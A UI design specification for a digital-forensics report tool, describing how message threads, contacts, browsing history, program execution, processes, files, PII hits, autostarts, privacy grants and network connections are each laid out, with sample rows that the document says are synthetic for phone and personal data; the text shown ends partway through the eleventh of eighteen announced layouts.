# ForenSight report: representation archetypes

Planner output for task 2 of the apple-redesign exploration. **18 archetypes cover all 209
sub-artifacts** in `src/report-template/src/modules/sub-artifact-briefs.json`. Each one is mapped
in `archetype-map.json` (209/209, checked by script: no missing names, no extra names, and every
showcase maps to its own archetype).

The maker renders each archetype once, as a full screen, using its **showcase** sub-artifact and
the sample rows given here.

## The rule each archetype had to pass

An archetype only exists if it shows the data in a shape a table cannot: a thread, a tree with
real depth, a graph, bars on a time axis, a calendar, a grid of things you look at. Where the
honest answer was "a list", the list is still designed. It gets grouping, a derived headline per
row and its own hierarchy. Those cases are named at the end.

Field names below are the real `Fields` keys, taken from real `facts.json` sweeps: Mac
2026-CF-1105, Windows laptop p2-sweep, Windows VM, Linux VM 2026-09-20, iPhone 2026-CF-0105 and
Android android_test_1. **Phone and PII sample values are synthetic.** They keep the real shape
but the values are invented, because the real sweeps hold live personal data such as phone
numbers, an Aadhaar number and message bodies. Desktop samples are real values from the
operator's own test machines.

## Shared anatomy (every archetype)

- **Header strip.** Sub-artifact name, count ("1,382 programs from 1,382 records"), the
  `Table | <View>` toggle, and the brief's one-line `summary`. The trim banner goes here too
  ("Showing X of Y"), unchanged from today.
- **Filter bar.** The global search, date and noise filters stay. Archetype filters are
  segmented controls or chips, never dropdowns of raw values. Each one names its counts
  ("Deleted 42").
- **Stage.** The archetype itself, on a solid fill. Anything that scrolls or updates gets no
  backdrop-filter. Glass is for chrome only (UI.md).
- **Detail drawer.** The shared `ctx.openRecord(f)` drawer. It holds the full record with
  plain-language labels from `field-labels.js`, the raw values, `raw_line`/`raw_xml`, the source
  file, and `finding_refs` links. Every archetype opens it on click. Esc closes it.
- **Severity colours** only ever come from analyzer severity (`Severity`, and `risk` on analyzer
  facts). A collector's `risk_indicator` is a decoded fact. Render it as a neutral flag pill
  ("Runs from user folder"), never in a severity colour.
- **Empty state.** One sentence saying what an empty result means for *this* artifact, plus the
  brief's `matters` line. Never just "No data".
- **Print.** `.alt-host` is hidden and the table prints, as today.
- **Existing code to evolve from**, where a view already exists:
  `src/report-template/src/modules/alt-views/*.js`. It's named per archetype below.

---

## 1. Conversation — `conversation` (5)
**Question:** What did this person say, to whom, and when?
**Covers:** Messages, WhatsApp Messages, Call Log, WhatsApp Calls, WhatsApp Group Events.
**Existing:** `chat.js`, `chat-model.js`, `recents.js`. This archetype merges calls into the thread.

**Anatomy**
- **Left rail, the thread list.** One row per `thread_id` (or `counterpart` for SMS and calls).
  The headline is `chat_name` ?? `counterpart_name` ?? `counterpart`, with a monogram, the last
  message preview, a relative time, and a count badge. A group shows a member-count glyph.
- **Main pane, the thread.** Bubbles. Incoming sit left; outgoing sit right in accent. In a group,
  each incoming bubble is headed by `sender_chosen_name`, and the `counterpart_name` sits beside it
  when the two differ: that difference is evidence of a nickname or alias. Day separators come from
  `timestamp_utc`.
- **Inline items:**
  - Attachments use `message_type`, `attachment_type`, `attachment_names`,
    `attachment_size_bytes` and `duration_seconds`. Each is a tile with a type glyph and size.
  - Links show their `media_title`.
  - `deleted` renders as a struck "This message was deleted" bubble.
- **Calls** from Call Log and WhatsApp Calls in the same thread render as centred call pills:
  ↙ missed / ↗ outgoing / ↘ incoming, `call_type` voice/video, and `duration_seconds` as m:ss.
  `call_outcome` says why a call failed.
- **Group Events** from WhatsApp Group Events render as centred system notices ("Rohit added Neha";
  "Subject changed to …" from `new_subject`).
- **Thread header:** participants, the first and last message dates, the message/call/media counts,
  and a link to the person card (`people`).

**Filters:** Direction (All / Sent / Received) · Kind (Text / Media / Calls / Notices) ·
Has attachment · Deleted only · and a thread search that scrolls to and highlights matches.
**Drawer:** a bubble click opens the full record: `record_id`, `sent_by_sender_utc` against
`timestamp_utc` (send vs. receive), `read_utc`, `attachment_path`, and `source`.
**Empty:** "No messages were read from this device. On iPhone this needs the encrypted backup;
the footprint log says whether one was taken."

**Showcase: WhatsApp Messages (iOS).** Thread `wa:33`, chat_type `group`, chat_name
"Final Year Project — Group 7" (synthetic):

| timestamp_utc | direction | sender_chosen_name / counterpart_name | message_type | body / attachment |
|---|---|---|---|---|
| 2026-10-27T15:02:11Z | incoming | "Arjun" / Arjun K 14B (+91 98xxx 41207) | Text | "Did anyone get the dataset from Prof. Mehta?" |
| 2026-10-27T15:04:40Z | outgoing | — | Document | `Dataset_v2.xlsx` · application/vnd.ms-excel · 1.8 MB |
| 2026-10-27T15:05:02Z | incoming | "Neha ✨" / Neha Sharma | Image | image/jpeg · 337 KB |
| 2026-10-27T15:06:55Z | incoming | "Arjun" / Arjun K 14B | Text | (deleted = true) |
| 2026-10-27T18:20:00Z | (Group Event) | — | notice | "Arjun K 14B added +91 70xxx 18833" |
| 2026-10-27T21:47:30Z | incoming | (WhatsApp Calls) voice, answered = false | — | Missed group voice call |
| 2026-10-28T09:12:03Z | outgoing | — | Link | "https://drive.example.org/…", media_title "Project report draft" |

---

## 2. People & identities — `people` (10)
**Question:** Who is this person, who do they know, and which accounts are theirs?
**Covers:**
- Other people: Contacts, Contact Interactions, WhatsApp Group Summary.
- The person's own identities: Accounts (phone), User Accounts, Accounts (passwd/group),
  Recently Logged-On Users, Last Login (lastlog), Docker Registry Credentials,
  Autofill (Metadata) (a designed list).

**Existing:** `person-card.js`, `group-roster.js`.

**Anatomy:** a card grid, alphabetical with a letter index on the right edge, like iOS Contacts.
- **Contact card.** A monogram, `name`, `organisation`, and `phone_numbers` / `emails` as chips.
  A **linked-activity row** shows counts pulled from Messages, WhatsApp Messages, Call Log and
  WhatsApp Calls, matched on the last 10 digits. Each count is a link into `conversation`.
  `starred` shows a star. `account_type` (com.google / com.whatsapp) shows as small source glyphs.
- **Contact Interactions card.** The `counterpart_name`, then an interaction strip: a sparkline of
  `times_utc`, `first_utc` → `last_utc`, the `record_count`, and the `app`.
- **Group card** (WhatsApp Group Summary): `chat_name`, then `group_created_by` with
  `group_created_utc`. Below that, three stacked avatar rows: current members (admins
  ringed, from `admins_count`/`current_members`), former members, and removed members.
  Notice counts close the card.
- **Identity card** (accounts): the headline is `username` / `account_name`, the secondary line is
  the service or `account_type`.
  - Windows adds `sid` and `profile_path`; Linux adds `uid`, `shell` and `home_dir`.
  - A **login-shell flag**: `/bin/bash` versus `/usr/sbin/nologin` dims system accounts.
  - Last logon comes from `login_time_utc` / Last Login.
  - Separate groups: "People on this machine" (uid ≥ 1000, or real profiles) and "Service
    accounts" (collapsed).

**Filters:** Kind (People / Groups / Accounts) · Has activity · Starred · Source app.
**Drawer:** the full record, plus the linked threads listed with their counts.
**Empty:** "No contacts were read. On Android the contacts provider needs the collector app."

**Showcase: Contacts (iOS + Android merged, synthetic values):**

| name | phone_numbers | emails | organisation | account_type | linked counts |
|---|---|---|---|---|---|
| Kunal Goswami (Manager) | 95400 6xxxx | kunal@tns.example | TNS | com.google; com.whatsapp | 412 WA msgs · 37 calls |
| Neha Sharma | +91 98xxx 22014 | — | — | com.whatsapp | 1,208 WA msgs · 9 WA calls |
| Arjun K 14B | +91 98xxx 41207 | — | — | — | 96 WA msgs |
| Mom ⭐ (starred) | +91 99xxx 00311; 0124-xxxxxx | — | — | com.google | 214 calls · 61 SMS |
| Placement Cell | 1800-xxx-xxxx | placement@uni.example | University | com.google | 0 |

---

## 3. Web journey — `web-journey` (11)
**Question:** What was this person looking for online, and where did it lead?
**Covers:** Browsing History, Search Terms, Open Tabs / Sessions, Deleted History (Recovered),
Downloads, Top Sites, Sites Missing From History, Cookies (Metadata), Cache (Metadata),
Saved Logins (Metadata), Bookmarks.
**Existing:** `browser-sessions.js`. Extend it with a site dossier.

**Anatomy:** two panes.
- **Left, the journey.** A vertical timeline of sessions. A session is a run of events with less
  than 30 minutes between them.
  - Each session header gives the browser, `profile`, the time span, and a domain favicon strip.
  - Inside, one line per event with a glyph: → visit (`title` as the headline, domain muted),
    ? search (`term` in quotes, large, with `engine`), ↓ download (`target_path` file name with
    `received_bytes`/`total_bytes`), ▭ open tab, and ↺ recovered deleted visit (amber outline).
  - Grouped visits (`url_count`, `other_urls`) collapse with "+2 more on this page".
- **Right, the site dossier.** Click any domain. It shows everything about that host in one place:
  visit count and first/last visit, `rank` and `typed_count` from Top Sites, and the cookie count
  with `account_hint` (which suggests a logged-in account). It also shows the cache footprint
  (`documents`/`images`/`media`, `size_bytes`, `loaded_under_sites`), the saved login
  (`username_value`, `password_blob_present` → "password stored"), any bookmark, and the
  "Missing from history" statement when the site was wiped.
- **Bookmarks** appear as the browser's folder tree (`folder`) in a collapsible sidebar
  section. Each bookmark opens its dossier.

**Filters:** Browser · Profile · Event kind chips (Visits / Searches / Downloads / Tabs /
Recovered) · Site category (`site_category`) · Default browser only.
**Drawer:** the full record, plus `finding_refs` links into Correlated Finding.
**Empty:** "No browser profiles were found under any user home." If `Collection Blocked` facts
exist, link to them.

**Showcase: Browsing History (Mac, Chrome Profile 1), interleaved with Search Terms and Downloads:**

| kind | time (utc) | headline | detail |
|---|---|---|---|
| search | 2022-05-26T16:18:02Z | "virtual webcam for mac" | engine Google |
| visit | 2022-05-26T16:19:40Z | ManyCam — Free Virtual Webcam | manycam.com · visit_count 2 |
| download | 2022-05-26T16:22:28Z | ManyCam.dmg | download2.manycams.com · 98 MB |
| visit | 2022-05-26T17:40:12Z | Download SplitCam for macOS Mojave and Catalina | splitcam.com |
| download | 2022-05-26T17:46:20Z | SplitCam.dmg | splitcam.com |
| visit | 2022-05-26T18:29:10Z | Chrome Web Store | chrome.google.com |
| recovered | — | cashkaro.com | Sites Missing From History · recovered_from WAL |

---

## 4. Execution ledger — `execution-ledger` (9)
**Question:** What programs ran on this machine, how often, and which ones are out of place?
**Covers:** Prefetch, Amcache, Shimcache, BAM/DAM, UserAssist, Process Execution, Logged Process
Starts, Process Activity, Binary Integrity.
**Existing:** none. `day-timeline.js` shows these per event; this view is per program.

**Anatomy:** one row per program, not one per record. The key is the executable basename plus its
path.
- **Headline:** the program name (`executable` / `name_rot13_decoded` / `process_name` / the
  basename of `path`), with its full path muted beneath it.
- **Run strip:** a 30-day sparkline of run times (from `last_run_times_utc` split on `;`, or the
  first/last start), a big `run_count`, and the last run as a relative time.
- **Corroboration dots:** one dot per source in `execution_sources` (Amcache · Prefetch ·
  Shimcache · Process Snapshot …), filled where present. "Seen in 5 sources" is the strongest
  fact on the row.
- **Flags** (neutral pills): `risk_indicator`, "Outside Program Files" (decoded from the path),
  `signature_status` Unsigned, `double_extension`.
- **Grouping:** "Out of place" (any flag, or a path under Users/Temp/Downloads) is pinned on top.
  Then "Third-party", then "Windows / OS" (collapsed with a count).

**Filters:** Source chips (Prefetch / Amcache / …) · Ran in date range · Flagged only · User
(from BAM `user_sid` → name, or UserAssist `user`).
**Drawer:** every record that fed the row, grouped by source (e.g. Prefetch's
`non_system_files_sample`, `volume_serial`; Amcache's `sha1`, `publisher`), plus `finding_refs`.
**Empty:** "Prefetch is disabled on this machine, or the volume is an SSD with it turned off.
Amcache and BAM still cover execution."

**Showcase: Prefetch (Windows laptop):**

| executable | executable_path | run_count | last_run_times_utc (first 3) | execution_sources | flag |
|---|---|---|---|---|---|
| BLEACHBIT.EXE | \PROGRAM FILES\BLEACHBIT\BLEACHBIT.EXE | 1 | 2026-10-19T21:10:30Z | Amcache, Prefetch, Process Execution, Shimcache | finding COR-CHAIN-01 |
| TOR.EXE | \USERS\MANISHA MALIK\DESKTOP\TOR BROWSER\BROWSER\TORBROWSER\TOR\TOR.EXE | 4 | 2026-10-19T20:58:02Z; 2026-10-18T…; 2026-10-17T… | Amcache, Prefetch, Process Snapshot, Shimcache | under user folder |
| ACCFIXPACKFOLDERCLEANER.EXE | \PROGRAM FILES (X86)\ACER\CARE CENTER\… | 13 | 2026-10-19T20:40:20Z; 2026-10-17T20:38:06Z; 2026-10-17T18:51:30Z | Amcache, Prefetch, Shimcache | — |
| ACCUSERPS.EXE | \PROGRAM FILES\ACERCCAGENT\ACCUSERPS.EXE | 1 | 2026-10-17T18:49:30Z | Amcache, Prefetch, Process Snapshot, Shimcache | — |
| ACERGAICAMERAW.EXE | \WINDOWS\SYSTEM32\DRIVERSTORE\… | 11 | 2026-10-19T20:37:43Z; … | Amcache, Binary Integrity, Prefetch, Process Snapshot, Shimcache | OS group |

---

## 5. Process tree — `process-tree` (4)
**Question:** What was running at capture time, and what launched it?
**Covers:** Process Snapshot, Running Processes, Running Encryptor Process, Process Memory
Footprint (a designed list on its own; see the end).
**Existing:** `process-tree.js`.

**Anatomy:** an indented tree with disclosure triangles, built from `pid`/`ppid`
(`process_id`/`parent_process_id` on phones), rooted at launchd, systemd or System.
- **Row headline:** the process name, the basename of `image`, with `pid` small and `user`
  as a chip.
- **Secondary:** `cmdline`, shown only where it differs from `image`. `start_time_utc` is
  relative.
- **Weight bar:** RSS, joined by pid from Process Memory Footprint where present.
- **Flags:** `is_path_verified` not verified, a user-writable path, and Known-Bad or Running
  Encryptor membership. These are cross-module analyzer facts and they colour the node's left
  rule with the analyzer severity.
- **Collapse rule:** subtrees with 20 or more identical children (Brave Helper ×35) collapse to
  "35 × Brave Browser Helper (Renderer)".

**Filters:** User · "Only non-OS" (hides /System, /usr/libexec and C:\Windows subtrees but keeps
ancestors of anything shown) · Flagged · Search, which expands the path to each match.
**Drawer:** the full record, `process_lineage`, `execution_sources`, and network connections owned
by this pid (Network Connections sibling lookup).
**Empty:** "The process list is captured live; this was an offline or image scan."

**Showcase: Process Snapshot (Mac):**

| pid | ppid | user | image | cmdline | start_time_utc |
|---|---|---|---|---|---|
| 1 | 0 | root | /sbin/launchd | /sbin/launchd | 2026-09-29T18:03:18Z |
| 569 | 1 | root | /usr/libexec/logd | /usr/libexec/logd | 2026-09-29T18:04:56Z |
| 28749 | 1 | priyanshu | /Applications/Brave Browser.app/Contents/MacOS/Brave Browser | (same) | 2026-11-04T06:30:12Z |
| 53202 | 28749 | priyanshu | …/Brave Browser Helper (Renderer).app/… | --type=renderer … | 2026-11-04T06:33:59Z |
| 993 | 1 | priyanshu | /usr/libexec/rapportd | /usr/libexec/rapportd | 2026-09-29T18:05:40Z |
| 61010 | 1 | priyanshu | /Applications/Utilities/Terminal.app/Contents/MacOS/Terminal | (same) | 2026-11-05T10:30:51Z |
| 61022 | 61010 | root | /usr/bin/sudo | sudo dotnet …/triage.dll scan | 2026-11-05T10:31:07Z |

---

## 6. File explorer — `file-explorer` (33)
**Question:** Which folders and files did this person touch, create or delete?
**Covers:**
- Navigation evidence: ShellBags, Recent Items (MRU), Recent Files (XBEL), LNK Files, the two
  JumpList kinds.
- Change journals: File Activity Timeline, NTFS $UsnJrnl, macOS FSEvents, Spotlight Store.
- Deleted items: NTFS $MFT (Deleted), Recycle Bin, Trash, ext4 Journal, XFS Log, Btrfs, APFS
  Snapshot, Podman Whiteout.
- Container trees: Podman Upper Layer, Podman Container Changes, Podman Image Baseline, Podman
  Volume Content, Docker Volume, Podman Volume.
- Archives: Archive Contents.
- Files found by kind: Virtual Machine Disk Files, Crypto Wallet Files, File Hash.
- Encrypted files: EFS Encrypted File, Archive Encryption, the three encrypted-container kinds.

**Existing:** `file-explorer.js`.

**Anatomy:** a Finder column/outline hybrid.
- **Left, the folder tree.** Built from the path field (`resolved_path`, `path`, `full_path`,
  `original_path`, `target_path`, `href` decoded, `deleted_path`). Each folder shows a count badge
  and a red "n deleted" badge.
- **Right, the selected folder's contents.** One line per item: name, kind glyph (`is_directory`),
  size, and the most relevant time for that artifact. The time differs by source: the
  ShellBags/LNK `accessed_utc`, the deletion time, the change time, or the `added_utc`.
- **Deleted items** are ghosted (50% opacity, strikethrough name) and carry a **recoverability
  pill** (`recoverable` / `content_state` / `path_confidence`): Recoverable · Name only ·
  Overwritten. Clicking "original location" jumps to that folder.
- **Change-journal subs** (UsnJrnl, FSEvents, File Activity Timeline, Spotlight) add a **change
  histogram** above the contents for the selected folder. Its bars count changes per day by
  `change_types` / `event_flags_decoded` (Created / Modified / Renamed / Deleted).
  `created_then_deleted` and `bulk_create_summary` show as callouts.
- **Lock badge** on encrypted items, with `entropy` where present.
- **Archive Contents** and the container layers: each archive or container is its own root. A
  double-extension entry (`double_extension_entries`) carries a flag pill.
- **Breadcrumb** above the contents. The root list starts at drives and volumes on Windows
  ("This PC › D:\"), `/Users/<name>` on Mac, and `/home/<name>` on Linux.

**Filters:** Deleted only · Changed in date range · Kind (Folders / Documents / Images /
Executables / Archives by extension) · User (from the profile segment of the path).
**Drawer:** the full record, MFT numbers, all four SI and FN timestamps side by side (a SI≠FN
mismatch is flagged as a decoded fact), `hex_preview`/`resident_content_base64` where present,
and `sha256`.
**Empty:** "No browsed folders were recorded for any user (ShellBags are written by Explorer
when a person opens a folder)."

**Showcase: ShellBags (Windows laptop, user "Manisha Malik"):**

| resolved_path | name | item_type | created_utc | accessed_utc | key_last_write_utc |
|---|---|---|---|---|---|
| This PC | This PC | 0x1F | — | — | 2026-10-12T05:32:44Z |
| This PC\D:\ | D:\ | 0x2F | — | — | 2026-09-06T08:52:41Z |
| This PC\D:\sources | sources | 0x31 | 2023-02-08T11:23:22Z | 2023-02-07T17:00:00Z | 2025-02-12T13:47:16Z |
| This PC\C:\Users\Manisha Malik\Desktop\Tor Browser | Tor Browser | 0x31 | 2026-10-17T20:11:02Z | 2026-10-19T20:57:40Z | 2026-10-19T20:57:41Z |
| This PC\C:\Users\Manisha Malik\Documents\Accounts 2026 | Accounts 2026 | 0x31 | 2026-09-14T09:02:10Z | 2026-10-19T21:05:12Z | 2026-10-19T21:05:13Z |
| This PC\E:\ (USB, label "SANDISK") | E:\ | 0x2F | — | — | 2026-10-19T21:07:55Z |

Overlay on the same tree: one Recycle Bin row,
`C:\Users\Manisha Malik\Documents\Accounts 2026\ledger_final.xlsx`, deleted
2026-10-19T21:09:48Z, recoverable = true.

---

## 7. Gallery & reader — `content` (12)
**Question:** What does the content itself show?
**Covers:**
- Grid mode: Photos, Media, Recovered Pictures, Recovered Media, QuickLook Thumbnail Cache,
  Desktop Screenshot, Recovered Documents, Recovered Databases, Recovered Archives, Carved File
  Naming.
- Reading mode: Notes, Document Content.

**Existing:** `reader.js`, `carved-files.js`, `content-viewer.js`.

**Anatomy:** two modes, chosen by sub-artifact.
- **Grid**, like the Photos app.
  - Square thumbnails, from `ThumbnailBase64` when present, otherwise a type tile from the
    extension or `mime_type`. Day-section headers come from `taken_utc` ?? `timestamp_utc` ??
    `modified_utc`.
  - **Tile badges** sit in the corners: ▶ duration for video, "Screenshot" (`type`), 🗑 deleted
    with `deleted_utc`, "Hidden", ♥ favourite, a GPS pin when there are coordinates, and the
    "Saved by WhatsApp" source app (`saved_by`).
  - Recovered and carved tiles carry the offset and a "carved" corner. Carved File Naming
    replaces a tile's title with the matched original name.
- **Reader**, like Notes.
  - Left, the item list: `title` / filename, with folder groups and the modified time.
  - Right, the body (`body` / `text_content`). Entity hits from `entity_hits` are underlined,
    and clicking one jumps to its Hits in context row.
  - `locked` notes show a lock and the line "content not readable". `deleted` notes sit in a
    "Recently Deleted" folder.
  - `ocr_confidence` and `probabilistic_transcription` print as a quiet banner on top of
    OCR'd text.

**Filters:**
- Grid: Kind (Photo / Video / Screenshot) · Deleted · Hidden · Has location · Saved by (app).
- Reader: Folder · Has hits · Locked.

**Drawer:** a large preview (an image, or text with hits), then the full record, hashes, the
EXIF make/model, and `original_file_name`.
**Empty:** "The Photos library was not in the backup", or "Carving was not run (Lab mode only)."

**Showcase: Photos (iOS, synthetic values matching the real record shape):**

| file_name | kind / type | taken_utc | saved_by | flags |
|---|---|---|---|---|
| IMG_0244.JPG | Photo | 2026-10-28T17:54:15Z | WhatsApp (net.whatsapp.WhatsApp) | original_file_name B5…EE.jpg |
| IMG_0243.PNG | Photo | 2026-10-28T15:19:10Z | Google Pay (com.google.paisa) | original_file_name GooglePay_QR.png |
| IMG_0242.PNG | Photo / Screenshot | 2026-10-28T12:42:29Z | SpringBoard | — |
| IMG_0198.HEIC | Photo | 2026-10-21T08:03:51Z | Camera | gps 28.61, 77.21 · favorite |
| IMG_0056.MOV | Video (13 s) | 2026-10-06T14:40:13Z | Camera | gps 28.55, 77.22 · deleted 2026-10-07T20:18:49Z |
| IMG_0031.JPG | Photo | 2026-09-30T22:15:40Z | Camera | hidden = true |

---

## 8. Hits in context — `hits-in-context` (13)
**Question:** Where did a watched term, identity number or known-bad file turn up, and in what
words?
**Covers:** Keyword Hit, PII Hit, Regex Hit, YARA Hit, Crypto Address Watchlist Hit, Phone
Watchlist Hit, Phone Indicator Match, Phone Indicator Heuristic, Hash Match, Hash Match
(Conflict), Known-Bad Process Image, Known-Bad Image (Conflict), YARA Scan Result.
**Existing:** `hits-in-context.js`.

**Anatomy:** grouped by matched value. One value is one card, however many places it appears.
- **Card headline:** the matched value, from `matchedValue` / `address` / `ruleName` / `sha256`.
  It's masked by default for PII (`6255 •••• 5134`) with click-to-reveal. Next to it go the entity
  kind (`entityType` decoded: "Aadhaar number", "Email", "JWT"), a **checksum seal** when
  `checksumValid` is True (the Medium→High rule from UI.md), and the analyzer severity badge.
- **Occurrences:** one line per source, beneath the headline. Each shows `contextSnippet` with the
  match highlighted, then the source sub-artifact and field (`sourceSubArtifact` · `fieldName`) as
  a link to that record, then `path`.
  - Image sources show `ThumbnailBase64` inline, with `ExifModel`.
- **Hash and YARA cards** show `path`, the list or rule (`listOrSet` / `listName` / `ruleName`,
  `meta.description`) and "running now". Conflict variants show both lists side by side.
- **YARA Scan Result** groups by outcome: Matched / Clean / Could not check.

**Filters:** Kind (PII / Keyword / Regex / YARA / Hash / Watchlist) · Entity type · Checksum
valid only · Source sub-artifact · Severity.
**Drawer:** the full hit record, plus the source record itself (cross-module lookup).
**Empty:** "No keyword list or hash set was supplied in sidecar/." That is a configuration
state, not "nothing found".

**Showcase: PII Hit (Mac, values synthetic):**

| entityType | matchedValue | checksumValid | sourceSubArtifact · fieldName | contextSnippet | severity |
|---|---|---|---|---|---|
| IN_AADHAAR | 4821 •••• 7730 | True | Document Content · text_content (`/Users/…/Downloads/scan_0412.jpg`, OCR, iPhone 15 Pro EXIF) | "…Jhajjar, Haryana, 124505 **4821 3390 7730** = DX 1947…" | High |
| EMAIL_ADDRESS | r.verma.work@gmail.example | False | Saved Logins (Metadata) · username_value (×5) | "r.verma.work@gmail.example" | Medium |
| EMAIL_ADDRESS | r.verma.work@gmail.example | False | Browsing History · title | "Inbox (2) - **r.verma.work@gmail.example** - Gmail" | Medium |
| JWT | eyJ0eXAiOiJKV1Qi… | False | Downloads · source_url | "…/documents/fe45…/pdf?jwt=**eyJ0eXAi…**" | High |
| CREDIT_CARD | 4111 •••• 1111 | True | Autofill (Metadata) · field_name | "card number ending **1111**" | High |

The two email rows collapse into one card with two occurrences.

---

## 9. Persistence board — `persistence-board` (10)
**Question:** What starts by itself, when, and which of those are not stock?
**Covers:** Run Keys, Scheduled Tasks, Service Installs, Persistence (cron), (systemd units),
(XDG autostart), (rc.local), (On-Disk Catalog), (Live Snapshot), Persistence Path Evasion.
**Existing:** `startup-board.js`.

**Anatomy:** a board with **four columns by trigger**: At boot · At login · On a schedule ·
On an event / other. The column comes from the mechanism:
- `type` LaunchDaemon → boot, LaunchAgent → login.
- `trigger_summary` LogonTrigger → login, CalendarTrigger → schedule.
- A Run key → login. A service `start_type` Automatic → boot.
- cron → schedule. The systemd `wanted_by` multi-user → boot.

**Card contents**
- **Headline:** the friendly name (`name`, `task_name` without the leading `\`, `unit_name`,
  `display_name`), with the mechanism as a small caption ("LaunchAgent · user").
- **Secondary:** what it runs (`target`, `exec_command`, `program`, `exec`, `entry`), with the
  arguments muted.
- **Footer:** the signer (`signature_signer` or "Unsigned"), the user or account
  (`run_as_account` / `scope` / `owner`), and the schedule in plain words ("Every day at 03:14",
  decoded from CalendarTrigger or `start_interval_or_calendar`).
- **Non-standard lift:** each column splits into "Not stock" on top (accent outline) and
  "Stock" collapsed with a count. A card is not stock when it has a user-writable path,
  `binary_path_outside_system_dirs` True, is unsigned, has a `risk_indicator`, or matches Path
  Evasion. Path Evasion facts merge into the card they're about and add an "Evasive path"
  pill with `signals`.

**Filters:** Mechanism (Run key / Task / Service / LaunchAgent / cron / systemd …) · Scope
(User / System) · Not-stock only · Signed/Unsigned.
**Drawer:** the full record, `source_file`, `hook_snippet_first_4kb`, `execution_sources` (did it
actually run?), and `finding_refs`.
**Empty:** "No user-added autostarts. The stock OS entries are filtered at collection."

**Showcase: Persistence (Live Snapshot), mixed OS rows (real):**

| type | name | target | launch_dir / start | flags |
|---|---|---|---|---|
| Service | SeedUserSvc ("Seed User Service") | C:\Users\Public\SeedSvc\updsvc.exe | Automatic · LocalSystem | outside system dirs · finding COR-SIGNALS-01 |
| LaunchAgent | com.slatedigital.analytics | ~/Library/Application Support/Slate Digital Connect/SDACollector/…collector-arm64 | ~/Library/LaunchAgents · run_at_load | user folder |
| LaunchAgent | homebrew.mxcl.mongodb-community | /opt/homebrew/opt/mongodb-community/bin/mongod | ~/Library/LaunchAgents | — |
| LaunchAgent | com.dropbox.dropboxmacupdate.xpcservice | — | ~/Library/LaunchAgents | — |
| Run key | OneDrive | "C:\Users\Manisha Malik\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background | HKCU (Manisha Malik) | runs from user-writable location · signed Microsoft |
| Scheduled Task | AcerCMUpdateTask2.9.25180 | "C:\Program Files (x86)\Acer\Amundsen\2.9.25180\awc.exe" /task | CalendarTrigger 2025-07-11T03:06:53; LogonTrigger | signed Acer · stock (collapsed) |

---

## 10. Permission matrix — `permission-matrix` (4)
**Question:** Which apps were allowed to reach the camera, microphone, files, location or
network?
**Covers:** Privacy Grants (TCC), Privacy Grant Risk, Permission Use (Android), Firewall.
**Existing:** none.

**Anatomy:** a matrix.
- **Rows** are apps: `client` resolved to an app name (bundle id → name; a path → basename),
  sorted by risk, then by count.
- **Columns** are capabilities, decoded to plain words: kTCCServiceSystemPolicyAllFiles →
  "Full Disk", Camera, Microphone, ScreenCapture → "Screen recording", Accessibility,
  Location, Contacts, Photos, and Network (Firewall).
- **Cells:**
  - ● Allowed (filled), ○ Denied (outline), ◐ Limited, blank for never asked.
  - Hovering a cell shows `last_modified_utc` or `last_allowed_utc` / `last_use_length`.
  - Privacy Grant Risk facts tint their cell's ring in the analyzer severity, with `assessment`
    on hover.
- **Scope split:** System grants on top, per-user grants below (`scope`). Android rows add an
  app-kind chip (`app_kind` user/system); system apps are collapsed.
- **Firewall:** the global state (enabled, stealth, block-all) is a header pill row. App rules
  become the Network column.

**Filters:** Capability chips · Allowed only · User apps only · Recently changed (date range).
**Drawer:** the grants for this app in time order, with `source_db` and `auth_value_raw`.
**Empty:** "No privacy grants were readable. TCC.db needs Full Disk Access for the scanner."

**Showcase: Privacy Grants (TCC) (Mac):**

| client | service | auth_value | scope | last_modified_utc |
|---|---|---|---|---|
| dev.forensight.gui | kTCCServiceSystemPolicyAllFiles | Denied | system | 2026-10-31T13:07:41Z |
| …/ForenSight.Gui/bin/Release/net8.0/ForenSight.Gui | kTCCServiceSystemPolicyAllFiles | Allowed | system | 2026-10-25T00:38:36Z |
| com.apple.Terminal | kTCCServiceSystemPolicyAllFiles | Allowed | system | 2026-09-12T10:02:00Z |
| us.zoom.xos | kTCCServiceMicrophone | Allowed | user | 2026-08-02T14:11:09Z |
| us.zoom.xos | kTCCServiceScreenCapture | Allowed | system | 2026-08-02T14:12:30Z |
| com.splitcam.app | kTCCServiceCamera | Allowed | user | 2022-05-26T17:52:44Z |
| com.brave.Browser | kTCCServiceCamera | Denied | user | 2026-03-19T09:40:01Z |

---

## 11. Neighbourhood graph — `connection-graph` (11)
**Question:** What has this machine talked to or been plugged into?
**Covers:** Network Connections, C2 Endpoint Match, Connected Devices (ARP), Duplicate MAC
Address, SSH Keys/Trust, Mapped Network Drives, Wi-Fi Networks (Visible), External IP, USB
Device History, Bluetooth Devices, Trusted ADB Keys.
**Existing:** `connection-map.js`. That view is radial, network only; this one adds the
physical inner ring.

**Anatomy:** a radial graph with this machine at the centre. Its label is the hostname, with
the External IP on the outer edge.
- **Inner ring, physical:** USB devices (`vendor` `product`, `serial_number`), Bluetooth devices
  (`name`, `device_type`) and trusted computers (`computer_label`). Each node shows its last
  connection.
- **Middle ring, the local network:** ARP neighbours (`ip`, `manufacturer`), mapped shares, and
  SSH known hosts (`host`, or "hashed host"). Duplicate-MAC pairs get a twin link.
- **Outer ring, remote endpoints:** grouped by owning process. Each **edge** runs from the process
  chip on the centre's rim to `remote_address`. The edge state is ESTABLISHED (solid), LISTEN
  (a port stub on the rim, no edge) or other (dashed). C2 matches turn the edge and node to the
  analyzer severity.
- Remote addresses are grouped by /24 or /48 and port ("2606:4700::/48 :443 ×3"). There is no
  hostname resolution: the report is offline.

**Filters:** Ring chips (Physical / LAN / Remote) · State (Established / Listening) · Process ·
Flagged only.
**Drawer:** the node's records. A USB node shows `connect_times` as a mini lifespan, plus
`first_connected`, `last_removed` and the volume name. A remote node shows every socket to it
with pid and owner.
**Empty:** "Live sockets are captured live; this was an offline scan." Physical history still
shows when there is any.

**Showcase: Network Connections (Mac live), plus USB Device History and ARP rows:**

| ring | node | detail |
|---|---|---|
| remote | 140.82.113.26:443 | TCP ESTABLISHED · Brave Browser Helper (pid 28760, ppid 28749) |
| remote | [2606:4700:90c2:7cbc::/64]:443 ×3 | TCP ESTABLISHED · Brave Browser Helper |
| remote | [2607:6bc0::10]:443 ×2 | TCP ESTABLISHED · Brave Browser Helper |
| listen | 127.0.0.1:9050 | TCP LISTEN · tor (pid 11248), finding COR-ANON-01 (Windows VM row, use it for the "flagged" state) |
| LAN | [fe80:b::a4f6:e8ff:fe96:564]:51263 | TCP ESTABLISHED · rapportd (pid 993): Apple device-to-device |
